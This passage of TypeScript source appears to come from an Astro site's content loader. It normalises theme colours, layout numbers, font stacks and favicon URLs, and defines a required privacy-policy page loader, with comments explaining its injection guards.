    buttonFill: hexOrEmpty(d.buttonFill),
    buttonInk: hexOrEmpty(d.buttonInk),

    palette: Object.fromEntries(
      ([
        'groundDark',
        'surfaceDark',
        'surface2Dark',
        'lineDark',
        'lineStrongDark',
        'inkDark',
        'inkMutedDark',
        'inkFaintDark',
        'groundLight',
        'surfaceLight',
        'surface2Light',
        'lineLight',
        'lineStrongLight',
        'inkLight',
        'inkMutedLight',
        'inkFaintLight',
        'dangerDark',
        'dangerLight',
      ] as const).map((k) => [k, hexOrEmpty((d as Record<string, unknown>)[k])])
    ),
    /*
     * Coerced, not cast. `as number` is a compile-time assertion and does
     * nothing at runtime — a string arriving in one of these fields would be
     * interpolated straight into the inline <style> as `${contentWidth}px`,
     * which is the same injection the colours above are guarded against. The
     * Studio declares them as numbers; the API does not enforce that.
     */
    layout: {
      contentWidth: numOrNull(d.contentWidth),
      radiusScale: numOrNull(d.radiusScale),
      gutterScale: numOrNull(d.gutterScale),
      logoScale,
    },

    /* Keys in, stacks out. The Studio stores `bricolage`; the site needs the
       whole fallback chain, which lives in `config/fonts.ts` and is never
       written into the CMS — so a fallback can be improved without an edit. */
    fonts: {
      display: fontStack(d.fontDisplay),
      body: fontStack(d.fontBody),
      label: fontStack(d.fontLabel),
      mono: fontStack(d.fontMono),
    },
    /* The global scale is folded in HERE, once, rather than in the template.
       Both numbers are percentages in the Studio because that is how an
       editor thinks about text size; CSS wants a plain multiplier. */
    typeRoles: TYPE_ROLES.map((r) => {
      const cap = r.name[0].toUpperCase() + r.name.slice(1);
      const read = (suffix: string) => Number((d as Record<string, unknown>)[`type${cap}${suffix}`]);
      const scale = ((d.textScale as number) / 100) * (read('Scale') / 100);
      return {
        name: r.name,
        /* Rounded so the emitted CSS does not carry sixteen decimal places
           of floating-point noise on every one of five variables. */
        scale: Math.round(scale * 1e4) / 1e4,
        weight: read('Weight'),
        track: read('Track'),
      };
    }),
    /* Every size the head and the manifest declare, resolved once here so
       neither has to know the image lives on a CDN. An SVG upload also gets
       its own entry, because the CDN does not transform SVGs and the `type`
       attribute has to say what is actually served. */
    ...(favicon
      ? {
          icon: {
            ...(isSvgAsset(favicon) ? { svg: imageUrl(favicon, 512) } : {}),
            png32: iconUrl(favicon, 32),
            png180: iconUrl(favicon, 180),
            png192: iconUrl(favicon, 192),
            png512: iconUrl(favicon, 512),
          },
        }
      : {}),
    /* Attribute values, so Astro escapes them — but they also feed the web
       manifest as JSON, and a non-colour here is meaningless everywhere it
       lands. Same guard, one rule for all colour fields. */
    themeColor: hexOrEmpty(d.themeColor) || DARK_GROUND,
    themeColorLight: hexOrEmpty(d.themeColorLight) || LIGHT_GROUND,
    backgroundColor: hexOrEmpty(d.backgroundColor),
    appName: d.appName,
    appShortName: d.appShortName,
    appDescription: d.appDescription,
  };
}

/* ------------------------------------------------------------------ */
/* Privacy policy                                                      */
/* ------------------------------------------------------------------ */

export interface PrivacyPage {
  eyebrow: string;
  title: string;
  lead: string;
  /** ISO date. The page prints it as the "last updated" line. */
  lastUpdated: string;
  lastUpdatedLabel: string;
  /** Portable Text. Rendered by the page, not by the loader — see the note
      on `sanityPrivacyPage` for why it does not go through `renderBody`. */
  body: unknown[];
  contactHeading: string;
  contactLead: string;
  seoTitle?: string;
  seoDescription?: string;
  /* The sharing card and the search-visibility switch, shared with every
     other content type — see seoFields in the Studio. */
  ogImage?: SanityImage;
  noindex: boolean;
  canonicalUrl?: string;
}

/**
 * The privacy policy.
 *
 * REQUIRED, and this is the singleton it matters most for. A blank privacy
 * page is not a missing section — it is a legal document the site claims to
 * have and does not, on a page every form on the site links to. A production
 * build fails rather than publish that.
 */
const EMPTY_PRIVACY: PrivacyPage = {
  eyebrow: '',
  title: '',
  lead: '',
  lastUpdated: '',
  lastUpdatedLabel: '',
  body: [],
  contactHeading: '',
  contactLead: '',
  noindex: false,
};

export async function getPrivacyPage(): Promise<PrivacyPage> {
  const entry = await getEntry('privacyPage', 'privacyPage');
  if (!entry || (entry.data.draft && !previewMode))
    return missingSingleton('privacyPage', 'privacyPage', EMPTY_PRIVACY);

  return entry.data as unknown as PrivacyPage;
}
